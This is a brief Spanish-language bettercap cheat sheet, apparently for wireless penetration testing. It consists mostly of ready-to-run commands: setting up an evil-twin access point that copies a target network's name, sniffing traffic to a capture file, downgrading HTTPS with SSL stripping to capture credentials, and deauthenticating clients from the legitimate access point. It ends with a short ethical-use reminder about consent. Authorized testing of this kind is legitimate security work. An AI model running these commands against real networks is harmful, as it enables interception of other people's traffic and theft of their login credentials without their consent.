# bettercap — Evil Twin y MitM

```bash
sudo bettercap -iface wlan0
```

## Comandos en Consola Interactiva

```bash
# Evil Twin
set wifi.ap.ssid "NOMBRE_RED_OBJETIVO"
set wifi.ap.channel 6
set wifi.ap.encryption "WPA2"  # opcional
wifi.ap on

# Sniffing
net.sniff on
set net.sniff.output /tmp/bettercap_cap.pcap
set net.sniff.verbose true

# HTTPS downgrade (capturar credenciales)
set https.proxy.sslstrip true
https.proxy on

# Ver clientes conectados al AP falso
wifi.show

# Deauth de AP legitimo (para forzar reconexion)
wifi.deauth [BSSID_AP_LEGITIMO]

# Todo de golpe (Evil Twin + sniff)
set wifi.ap.ssid "TargetSSID"
wifi.ap on; net.sniff on
```

## Uso Etico
```
Documentar: N clientes conectaron en X minutos
NO extraer credenciales reales sin consentimiento explicito
Capturar solo trafico necesario como evidencia de impacto
```
